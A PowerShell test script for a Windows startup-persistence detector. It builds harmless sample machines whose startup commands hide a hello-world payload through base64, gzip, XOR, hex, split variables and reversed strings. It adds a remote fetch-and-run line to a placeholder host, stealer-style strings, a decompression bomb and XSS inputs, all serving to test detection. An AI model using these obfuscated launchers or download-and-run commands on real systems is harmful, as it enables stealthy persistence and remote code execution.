<#
.SYNOPSIS
    Tests the checker with harmless, made-up samples. Nothing is planted where Windows would start it.
.PARAMETER SaveResults
    Writes results\results.md, the list of what was caught, missed and wrongly flagged.
#>
param([switch]$SaveResults)

$ErrorActionPreference = 'Stop'
$root = Split-Path $PSScriptRoot
foreach ($part in 'Rules', 'Unscramble', 'Read-Windows', 'Read-Running', 'Find-Trail', 'Snapshot', 'Report', 'Daily') { . "$root\src\$part.ps1" }

$script:right = 0; $script:wrong = 0
function Test-That ([string]$What, [scriptblock]$Try) {
    $answer = try { [bool](& $Try) } catch { Write-Host "       $($_.Exception.Message)"; $false }
    if ($answer) { $script:right++; Write-Host "  ok   $What" } else { $script:wrong++; Write-Host "  FAIL $What" -ForegroundColor Red }
}

# --- Samples -------------------------------------------------------------------------------------------------------

# The hidden "malware". If anything ever ran it, there would be a file, and the last test looks for that file.
$proof   = Join-Path ([IO.Path]::GetTempPath()) "startup-trail-ran-$PID.txt"
$payload = "Set-Content '$proof' 'It ran'; Write-Output 'hello from the hidden script'"

$utf8  = [Text.Encoding]::UTF8.GetBytes($payload)
$utf16 = [Text.Encoding]::Unicode.GetBytes($payload)
function ConvertTo-B64 ([byte[]]$Bytes) { [Convert]::ToBase64String($Bytes) }
function Get-Packed ([byte[]]$Bytes, [string]$Kind) {
    $out  = New-Object IO.MemoryStream
    $pack = New-Object "IO.Compression.$Kind" ($out, [IO.Compression.CompressionMode]::Compress)
    $pack.Write($Bytes, 0, $Bytes.Length); $pack.Dispose()
    , $out.ToArray()
}
function Get-Xored ([byte[]]$Bytes, [int]$Key) { , [byte[]]($Bytes | ForEach-Object { $_ -bxor $Key }) }

# A PC with one startup command, some variables, and nothing else.
function New-Pc ([string]$Command, [Collections.IDictionary]$Variables = @{}, [string]$Kind = 'Startup entry') {
    [pscustomobject]@{
        Time = Get-Date; Admin = $false; OtherTasks = 0; Unread = @(); WeakSpots = @()
        Entries   = @(if ($Command) { New-Entry $Kind 'HKCU\Software\Microsoft\Windows\CurrentVersion\Run' 'Sample' $Command 'At sign-in' })
        Variables = @(foreach ($name in $Variables.Keys) { [pscustomobject]@{ Place = 'HKCU\Environment'; Name = $name; Value = $Variables[$name] } })
    }
}

$b64 = ConvertTo-B64 $utf16
$cut = [math]::Ceiling($b64.Length / 3)
$three = [ordered]@{ a = $b64.Substring(0, $cut); b = $b64.Substring($cut, $cut); c = $b64.Substring(2 * $cut) }
$many  = [ordered]@{}; for ($i = 0; $i * 20 -lt $b64.Length; $i++) { $many["part$($i + 1)"] = $b64.Substring($i * 20, [math]::Min(20, $b64.Length - $i * 20)) }

# The command that a hidden script needs to get out of its variable again.
$from = 'powershell -w hidden -c "iex ([Text.Encoding]::{0}.GetString([Convert]::FromBase64String({1})))"'

# Ways to hide the script. The list was written before the first run, so it also has tricks the checker can't open.
$tricks = @(
    @{ Trick = 'Plain script in a variable';                     Pc = New-Pc 'powershell -w hidden -c "iex $env:boot"' @{ boot = $payload } }
    @{ Trick = 'Base64 in a variable';                          Pc = New-Pc ($from -f 'Unicode', '$env:boot') @{ boot = $b64 } }
    @{ Trick = 'The same, started by a scheduled task';          Pc = New-Pc ($from -f 'Unicode', '$env:boot') @{ boot = $b64 } 'Scheduled task' }
    @{ Trick = 'Variable asked for as %boot%';                   Pc = New-Pc 'cmd /c "%boot%"' @{ boot = "powershell -c $payload" } }
    @{ Trick = 'Variable asked for by the start of its name';    Pc = New-Pc 'powershell -c "gc env:\bo* | iex"' @{ boot = $payload } }
    @{ Trick = 'Variable read straight from the registry';       Pc = New-Pc 'powershell -c "(gp HKCU:\Environment).boot | iex"' @{ boot = $payload } }
    @{ Trick = 'Words broken up with ` and +';                   Pc = New-Pc 'powershell -c "i`e`x (''$en''+''v:boot'')"' @{ boot = $payload } }
    @{ Trick = 'PowerShell -EncodedCommand, without a variable'; Pc = New-Pc "powershell -w hidden -e $b64" }
    @{ Trick = 'Base64 written backwards';                       Pc = New-Pc 'powershell -c "$x=$env:boot[-1..-9999]-join'''';iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))"' @{ boot = (Get-Backwards (ConvertTo-B64 $utf8)) } }
    @{ Trick = 'Script written backwards';                       Pc = New-Pc 'powershell -c "iex($env:boot[-1..-9999]-join'''')"' @{ boot = (Get-Backwards $payload) } }
    @{ Trick = 'Packed with gzip, then base64';                  Pc = New-Pc 'powershell -c "$b=[Convert]::FromBase64String($env:boot);$s=New-Object IO.Compression.GzipStream([IO.MemoryStream]$b,0);iex(New-Object IO.StreamReader $s).ReadToEnd()"' @{ boot = (ConvertTo-B64 (Get-Packed $utf8 'GZipStream')) } }
    @{ Trick = 'Packed with deflate, then base64';               Pc = New-Pc 'powershell -c "$b=[Convert]::FromBase64String($env:boot);$s=New-Object IO.Compression.DeflateStream([IO.MemoryStream]$b,0);iex(New-Object IO.StreamReader $s).ReadToEnd()"' @{ boot = (ConvertTo-B64 (Get-Packed $utf8 'DeflateStream')) } }
    @{ Trick = 'XOR with a number in the command';               Pc = New-Pc 'powershell -c "$b=[Convert]::FromBase64String($env:boot)|%{[char]($_ -bxor 0x23)};iex(-join $b)"' @{ boot = (ConvertTo-B64 (Get-Xored $utf8 0x23)) } }
    @{ Trick = 'Hex numbers';                                    Pc = New-Pc 'powershell -c "iex(-join($env:boot-split'' ''|%{[char][convert]::ToInt32($_,16)}))"' @{ boot = (($utf8 | ForEach-Object { $_.ToString('x2') }) -join ' ') } }
    @{ Trick = 'Letters written as numbers';                     Pc = New-Pc 'powershell -c "iex(-join([char[]]($env:boot-split'','')))"' @{ boot = ($utf8 -join ',') } }
    @{ Trick = 'Junk letters inside the base64';                 Pc = New-Pc ($from -f 'Unicode', '$env:boot.Replace(''#@'',''A'')') @{ boot = $b64.Replace('A', '#@') } }
    @{ Trick = 'Base64 twice';                                   Pc = New-Pc 'powershell -c "iex $env:boot"' @{ boot = (ConvertTo-B64 ([Text.Encoding]::UTF8.GetBytes($b64))) } }
    @{ Trick = 'Cut into three variables';                       Pc = New-Pc ($from -f 'Unicode', '($env:a+$env:b+$env:c)') $three }
    @{ Trick = 'Cut into many numbered variables';               Pc = New-Pc ($from -f 'Unicode', '(-join(1..99|%{[Environment]::GetEnvironmentVariable(''part''+$_)}))') $many }
    @{ Trick = 'Script in a variable that no command asks for';  Pc = New-Pc 'C:\Tools\clock.exe' @{ boot = $b64 } }
    @{ Trick = 'Script kept in another registry key';            Pc = New-Pc 'powershell -w hidden -c "iex (gp HKCU:\Software\Sample).code"' }
    @{ Trick = 'Downloads its script at every start';            Pc = New-Pc 'powershell -w hidden -c "irm https://example.invalid/a | iex"' }
    @{ Trick = 'XOR with the number somewhere else';            Pc = New-Pc 'powershell -c "$k=35;$b=[Convert]::FromBase64String($env:boot)|%{[char]($_ -bxor $k)};iex(-join $b)"' @{ boot = (ConvertTo-B64 (Get-Xored $utf8 35)) } }
    @{ Trick = 'Words put in order with -f';                     Pc = New-Pc 'powershell -c "&(''{1}{0}''-f''x'',''ie'') $env:boot"' @{ boot = $payload } }
    @{ Trick = 'A script in a folder for everybody';             Pc = New-Pc 'wscript.exe C:\Users\Public\Documents\update.js' }
    @{ Trick = 'A program file with a harmless name';            Pc = New-Pc 'C:\Users\Sample\AppData\Roaming\WinHelper\helper.exe' }
)

# Things that normal PCs have. None of them may be an alarm.
$jwt = (@('{"alg":"HS256","typ":"JWT"}', '{"sub":"1234567890","name":"Sample Person","iat":1516239022}' | ForEach-Object { (ConvertTo-B64 ([Text.Encoding]::UTF8.GetBytes($_))).TrimEnd('=') }) -join '.') + '.c2lnbmF0dXJlLW9mLXRoZS1zYW1wbGU'
$innocent = @(
    @{ What = 'OneDrive';                                Pc = New-Pc '"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background' }
    @{ What = 'Edge starting early';                     Pc = New-Pc '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start' }
    @{ What = 'Windows Security icon';                   Pc = New-Pc '%windir%\system32\SecurityHealthSystray.exe' @{ windir = '%SystemRoot%' } }
    @{ What = 'The normal desktop setting';              Pc = New-Pc 'explorer.exe' }
    @{ What = 'The normal sign-in setting';              Pc = New-Pc 'C:\Windows\system32\userinit.exe,' }
    @{ What = 'Path and PSModulePath';                   Pc = New-Pc '' @{ Path = '%SystemRoot%\system32;%SystemRoot%\System32\WindowsPowerShell\v1.0\;C:\Program Files\Git\cmd'; PSModulePath = '%ProgramFiles%\WindowsPowerShell\Modules;%SystemRoot%\system32\WindowsPowerShell\v1.0\Modules'; ComSpec = '%SystemRoot%\system32\cmd.exe'; PATHEXT = '.COM;.EXE;.BAT;.CMD;.VBS;.JS' } }
    @{ What = 'A web address of a proxy';                Pc = New-Pc '' @{ HTTPS_PROXY = 'http://proxy.example.invalid:8080' } }
    @{ What = 'A sign-in token';                         Pc = New-Pc '' @{ API_TOKEN = $jwt } }
    @{ What = 'A key made of random letters';            Pc = New-Pc '' @{ API_KEY = 'q7Zk3VxN0aTf9LbYw2RrUe8MhJd5CsGp1XoKi4Qv6Bn' } }      # made up, gitleaks:allow
    @{ What = 'A program that reads a normal variable';  Pc = New-Pc '"%ToolHome%\tool.exe" --quiet' @{ ToolHome = 'C:\Tools' } }
    @{ What = 'A task that runs a batch file';           Pc = New-Pc 'cmd /c "C:\Tools\backup.cmd"' }
    @{ What = 'A task that runs an office script';       Pc = New-Pc 'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\Program Files\Office IT\Report.ps1"' }
    @{ What = 'The Windows disk clean-up task';          Pc = New-Pc '%windir%\system32\cleanmgr.exe /autocleanstoragesense /d %systemdrive%' @{ windir = '%SystemRoot%' } }
    @{ What = 'A maker''s support tool';                 Pc = New-Pc 'rundll32.exe C:\Windows\system32\sample.dll,StartWatching' }
)

. "$PSScriptRoot\Places.ps1"

# --- Tests ---------------------------------------------------------------------------------------------------------

function Get-Answer ($Samples) {
    foreach ($sample in $Samples) {
        foreach ($entry in $sample.Pc.Entries) { Add-FileFact $entry }
        $found = @(Find-Trouble $sample.Pc)
        $level = if ($found) { $found[0].Level } else { 'Normal' }
        Write-Host ('  {0,-12} {1}' -f $level, $sample.What)
        [pscustomobject]@{ What = $sample.What; Level = $level }
    }
}

Write-Host "`nHidden scripts"
$caught = foreach ($sample in $tricks) {
    foreach ($entry in $sample.Pc.Entries) { Add-FileFact $entry }
    $found = @(Find-Trouble $sample.Pc)
    $level = if ($found) { $found[0].Level } else { 'Missed' }
    $read  = [bool](@($found.Steps.Text) -match 'hello from the hidden script')
    Write-Host ('  {0,-12} {1,-9} {2}' -f $level, $(if ($read) { 'read it' } else { '' }), $sample.Trick)
    [pscustomobject]@{ Trick = $sample.Trick; Level = $level; Read = $read }
}

Write-Host "`nInnocent things"
$flagged = @(Get-Answer $innocent) + @(Get-Answer $normal)

Write-Host "`nOther places"
$placed = @(Get-Answer $places)

Write-Host "`nRules"
$expected = Import-PowerShellDataFile "$PSScriptRoot\expected.psd1"
foreach ($row in $caught)  { Test-That "Hidden: $($row.Trick)" { "$($row.Level), $(if ($row.Read) { 'read' } else { 'not read' })" -eq $expected.Hidden[$row.Trick] } }
foreach ($row in $placed)  { Test-That "Place: $($row.What)" { $row.Level -eq $expected.Places[$row.What] } }
foreach ($row in $flagged) { Test-That "Innocent: $($row.What)" { $row.Level -eq "$($expected.Innocent[$row.What])$($expected.Normal[$row.What])" } }

Test-That 'Hidden code counts for its variable, two layers deep' { 'variable' -in @(Find-Trouble ($tricks | Where-Object Trick -eq 'Base64 twice').Pc)[0].Clues.id }
Test-That 'PATH does not count, even if a hidden script uses it' { 'variable' -notin @(Find-Trouble ($normal | Where-Object What -like 'Helper of an app*').Pc)[0].Clues.id }

Write-Host "`nReading"
# A copy of the real keys in a place where Windows starts nothing. It is taken away again right after.
$testKey = "Software\startup-trail-test-$PID\"
try {
    $hkcu = [Microsoft.Win32.Registry]::CurrentUser
    $run  = $hkcu.CreateSubKey("${testKey}Software\Microsoft\Windows\CurrentVersion\Run")
    $run.SetValue('Kept as it is', '%boot% %SystemRoot%', 'ExpandString')
    $run.SetValue('Sample', 'powershell -w hidden -c "iex $env:boot"')
    $run.SetValue('', 'the one without a name'); $run.Close()
    $var  = $hkcu.CreateSubKey("${testKey}Environment")
    $var.SetValue('boot', $payload); $var.SetValue('bytes', $utf8, 'Binary'); $var.SetValue('UserInitMprLogonScript', 'C:\Tools\logon.cmd'); $var.Close()
    $planted = Read-Windows $testKey
}
finally { [Microsoft.Win32.Registry]::CurrentUser.DeleteSubKeyTree($testKey.TrimEnd('\'), $false) }
$command = @{}; foreach ($entry in $planted.Entries) { $command[$entry.Name] = $entry.Command }
Test-That 'A name such as %boot% is not filled in while reading' { $command['Kept as it is'] -eq '%boot% %SystemRoot%' }
Test-That 'A value without a name is read too'                  { $command['(Default)'] -eq 'the one without a name' }
Test-That 'The special logon variable counts as a startup command' { $command['UserInitMprLogonScript'] -eq 'C:\Tools\logon.cmd' -and $planted.Variables.Name -notcontains 'UserInitMprLogonScript' }
Test-That 'From the registry to the alarm'                      { $all = @(Find-Trouble $planted); $all[0].Level -eq 'Alarm' -and $all[0].Entry.Name -eq 'Sample' }
Test-That 'Code that is saved as bytes is found'                { @(Find-Trouble $planted).Entry.Name -contains 'bytes' }
Test-That 'The test key is gone again'                          { -not [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($testKey.TrimEnd('\')) }

Write-Host "`nFiles"
# Real files, but harmless ones. The shortcut with the blanks stays in memory, because Windows Defender stops such a file.
$folder = Join-Path ([IO.Path]::GetTempPath()) "startup-trail-files-$PID"
New-Item -ItemType Directory $folder | Out-Null
try {
    $shell = New-Object -ComObject WScript.Shell
    $link  = $shell.CreateShortcut("$folder\Invoice.lnk")
    $link.TargetPath = "$env:windir\System32\notepad.exe"; $link.Arguments = 'notes.txt'; $link.Save()
    Test-That 'A real shortcut is read'                { $read = Read-Shortcut "$folder\Invoice.lnk" $shell; $read.Command -match 'notepad\.exe notes\.txt$' -and -not $read.Facts }
    Test-That 'Blanks that hide a command are noticed' { $read = ConvertFrom-Shortcut 'cmd.exe' ((' ' * 300) + '/c echo hello'); $read.Facts -contains 'padding' -and $read.Command -eq 'cmd.exe  /c echo hello' }
    [IO.File]::WriteAllText("$folder\words.exe", 'Login Data ... wallet.dat ... https://api.telegram.org/bot0')
    $entry = New-Entry 'Running program' 'x' 'x' "`"$folder\words.exe`"" 'Running now'; Add-FileFact $entry
    Test-That 'The words inside an unsigned file are read' { $entry.Signed -eq 'no' -and 'file-passwords' -in $entry.Facts -and 'file-sends' -in $entry.Facts }
    [IO.File]::WriteAllText("$folder\go.ps1", 'Write-Output "hello from the script file"')
    $script = New-Pc "powershell -w hidden -File `"$folder\go.ps1`""; Add-FileFact $script.Entries[0]
    Test-That 'A script file that a command starts is opened' { $all = @(Find-Trouble $script); $all[0].Steps.Kind -contains 'file' -and "$($all[0].Steps.Text)" -match 'hello from the script file' }
}
finally { Remove-Item -LiteralPath $folder -Recurse }
Test-That 'A program of Windows counts as signed' { (Get-Signed "$env:windir\explorer.exe") -eq 'yes' }
Test-That 'The file behind a command is found' {
    (Get-CommandFile '"C:\Program Files\A b\c.exe" /x') -eq 'C:\Program Files\A b\c.exe' -and (Get-CommandFile 'C:\Program Files\A b\c.exe /x') -eq 'C:\Program Files\A b\c.exe' -and
    (Get-CommandFile 'rundll32.exe C:\Users\Public\a.dat,Start') -eq 'C:\Users\Public\a.dat' -and (Get-CommandFile 'notepad') -eq ''
}
Test-That 'Versions are compared as numbers' { (Test-Older '7.9.0' '7.13') -and -not (Test-Older '7.20.0' '7.13') -and -not (Test-Older '26.06' '25.0') -and -not (Test-Older '' '7.13') }
Test-That 'It knows where only an administrator can write' { -not (Test-Open 'C:\Program Files\A\a.exe') -and (Test-Open 'C:\Windows\Temp\a.exe') -and (Test-Open 'C:\ProgramData\a.exe') }

Write-Host "`nDaily check"
$own = Get-DailyCommand 'C:\Tools\startup-trail'
Test-That 'It leaves out its own command'      { -not (Find-Trouble (New-Pc $own) $own) }
Test-That 'One other letter, and it is judged' { @(Find-Trouble (New-Pc ($own -replace 'Check-Startup', 'Check-Startup2')) $own).Count -eq 1 }
$seen = Join-Path ([IO.Path]::GetTempPath()) "startup-trail-seen-$PID.json"
try {
    $sick = @(Find-Trouble (New-Place 'Running program' $from))
    $sick[0].Entry.Name = 'powershell.exe (number 12)'
    Test-That 'A new finding is news'                             { @(Get-News $sick $seen).Count -eq 1 }
    $sick[0].Entry.Name = 'powershell.exe (number 99)'
    Test-That 'The same one is no news, even with another number' { @(Get-News $sick $seen).Count -eq 0 }
    $sick[0].Entry.Command += ' -other'
    Test-That 'Another command of the same program is news'       { @(Get-News $sick $seen).Count -eq 1 }
    Test-That 'The list holds no commands'                        { [IO.File]::ReadAllText($seen) -notmatch 'hidden|powershell' }
}
finally { Remove-Item -LiteralPath $seen -ErrorAction SilentlyContinue }

Write-Host "`nTexts made to cause trouble"
$zeros = New-Object byte[] 50MB
$bomb  = ConvertTo-B64 (Get-Packed $zeros 'GZipStream')
Test-That 'A small packed text that grows to 50 MB is cut off' { (Expand-Bytes ([Convert]::FromBase64String($bomb)) 'GZipStream' 0).Length -lt 3MB }
Test-That 'Long and strange texts are done within 30 seconds' {
    $clock = [Diagnostics.Stopwatch]::StartNew()
    foreach ($text in $bomb, ('a' * 400000), ('%' * 50000), ("'+'" * 50000), ('12,' * 50000), ('env:' * 50000), (' -w' * 50000), ('$a=' * 50000)) { $null = Find-Trouble (New-Pc $text @{ boot = $text }) }
    Write-Host "       $([math]::Round($clock.Elapsed.TotalSeconds, 1)) seconds"
    $clock.Elapsed.TotalSeconds -lt 30
}
Test-That 'Variables that point at each other end' { $null = Find-Trouble (New-Pc 'cmd /c %a%' @{ a = '%b%'; b = '%a%' }); $true }
Test-That 'A name with [ in it is no problem'      { $null = Find-Trouble (New-Pc 'cmd /c %a[b%' @{ 'a[b' = 'x' }); $true }
Test-That 'A program hidden in a variable is found' {
    $exe = New-Object byte[] 400; $exe[0] = 0x4D; $exe[1] = 0x5A; $exe[0x3C] = 0x80; $exe[0x80] = 0x50; $exe[0x81] = 0x45
    'program' -in @(Find-Trouble (New-Pc 'powershell -c "[Reflection.Assembly]::Load([Convert]::FromBase64String($env:lib))"' @{ lib = (ConvertTo-B64 $exe) }))[0].Clues.Id
}

Write-Host "`nReport"
$secret = 'S3cretKey' + ('Zx9' * 80)
$evil = New-Pc 'powershell -w hidden -c "iex $env:boot; irm http://example.invalid/<script>"' @{ boot = $payload; TOKEN = $secret }
$evil.Entries[0].Name = '<script>alert(1)</script><img src=x onerror=alert(2)>'
$page = New-Report $evil @(Find-Trouble $evil) $null
Test-That 'Web code in a name is shown as text, not run'     { $page -notmatch '<script|<img' -and $page -match '&lt;script&gt;alert' }
Test-That 'Addresses of malware can''t be clicked'           { $page -match 'hxxp://example\.invalid' -and $page -notmatch 'http://example' }
Test-That 'A long secret in a variable is not shown'         { $page -notmatch 'S3cretKey' -and $page -match 'letters, not shown' }
Test-That 'The report has the hidden script in it'           { $page -match 'hello from the hidden script' }
Test-That 'Old software gets its own part, and only if there is any' {
    $spot = [pscustomobject]@{ Name = 'WinRAR 7.01'; Text = 'Old.'; Cve = 'CVE-2025-8088'; Exploited = $true }
    $old = New-Pc 'C:\Tools\clock.exe'; $old.WeakSpots = @($spot); $none = New-Pc 'C:\Tools\clock.exe'; $none.WeakSpots = $null
    (New-Report $old @() $null) -match 'Doors to close.*WinRAR 7\.01.*used in real attacks' -and (New-Report $none @() $null) -notmatch 'Doors to close'
}
Test-That 'A place that could not be read is in the report'  { $evil.Unread = @('A closed key'); (New-Report $evil @() $null) -match 'What I could not read.*A closed key' }

Write-Host "`nSnapshot"
$file = Join-Path ([IO.Path]::GetTempPath()) "startup-trail-snapshot-$PID.json"
try {
    $before = New-Pc 'C:\Tools\clock.exe' @{ TOKEN = $secret; Old = 'x' }
    Test-That 'No snapshot yet is not an error'     { $null -eq (Compare-Snapshot $before $file) }
    Save-Snapshot $before $file
    Test-That 'The same PC has nothing new'         { $c = Compare-Snapshot $before $file; -not ($c.New + $c.Changed + $c.Gone) }
    Test-That 'The snapshot holds no values'        { [IO.File]::ReadAllText($file) -notmatch 'S3cretKey|clock\.exe' }
    $after = New-Pc 'C:\Tools\other.exe' @{ TOKEN = $secret; boot = $payload }
    Test-That 'New, changed and gone are told apart' { $c = Compare-Snapshot $after $file; "$($c.New)" -like '*boot' -and "$($c.Changed)" -like '*Sample' -and "$($c.Gone)" -like '*Old' }
    $sick = New-Pc 'powershell -c "iex $env:boot"' @{ boot = $payload }
    Save-Snapshot $sick $file
    Test-That 'A snapshot of an infected PC does not hide the alarm' { $c = Compare-Snapshot $sick $file; -not $c.New -and @(Find-Trouble $sick)[0].Level -eq 'Alarm' }
    [IO.File]::WriteAllText($file, '{"Made":"2026-')
    Test-That 'A damaged snapshot is an error, not "nothing new"' { try { $null = Compare-Snapshot $before $file; $false } catch { $_.Exception.Message -match "can't be read" } }
}
finally { Remove-Item -LiteralPath $file -ErrorAction SilentlyContinue }

Write-Host "`nSafety"
Test-That 'Nothing ran the hidden script' { -not (Test-Path -LiteralPath $proof) }
Test-That 'The hidden script does work, so the test above means something' {
    & ([scriptblock]::Create($payload)) | Out-Null
    $there = Test-Path -LiteralPath $proof; Remove-Item -LiteralPath $proof; $there
}

$alarms = @($caught | Where-Object Level -eq 'Alarm').Count
$looks  = @($caught | Where-Object Level -eq 'Look closer').Count
$missed = @($caught | Where-Object Level -eq 'Missed').Count
$falseA = @($flagged | Where-Object Level -eq 'Alarm').Count
$falseL = @($flagged | Where-Object Level -eq 'Look closer').Count
Write-Host "`nHidden scripts: $alarms alarms, $looks worth a look, $missed missed, of $($caught.Count). Innocent things: $falseA alarms and $falseL worth a look, of $($flagged.Count)."
Write-Host "Tests: $($script:right) right, $($script:wrong) wrong."

if ($SaveResults) {
    $lines = @(
        '# What it catches and what it misses on Windows', ''
        'Written by `tests\Run-Tests.ps1 -SaveResults`. The samples are made up and harmless. The hidden script only says hello.', ''
        "| | Alarm | Look closer | Nothing |", '|---|---|---|---|'
        "| $($caught.Count) ways to hide a script | $alarms | $looks | $missed |"
        "| $($placed.Count) other places | $(@($placed | Where-Object Level -eq 'Alarm').Count) | $(@($placed | Where-Object Level -eq 'Look closer').Count) | $(@($placed | Where-Object Level -eq 'Normal').Count) |"
        "| $($flagged.Count) innocent things | $falseA | $falseL | $($flagged.Count - $falseA - $falseL) |", ''
        '## Ways to hide a script', '', '| Way | Result | Could it read the script? |', '|---|---|---|'
        foreach ($row in $caught) { "| $($row.Trick -replace '\|', '\|') | $($row.Level) | $(if ($row.Read) { 'Yes' } else { 'No' }) |" }
        '', '## Other places', '', '| Place | Result |', '|---|---|'
        foreach ($row in $placed) { "| $($row.What) | $(if ($row.Level -eq 'Normal') { 'Nothing' } else { $row.Level }) |" }
        '', '## Innocent things', '', '| Thing | Result |', '|---|---|'
        foreach ($row in $flagged) { "| $($row.What) | $(if ($row.Level -eq 'Normal') { 'Nothing' } else { $row.Level }) |" }
    )
    [IO.File]::WriteAllText("$root\results\results.md", ($lines -join "`n") + "`n")
    Write-Host "Saved results\results.md"
}
exit $(if ($script:wrong) { 1 } else { 0 })
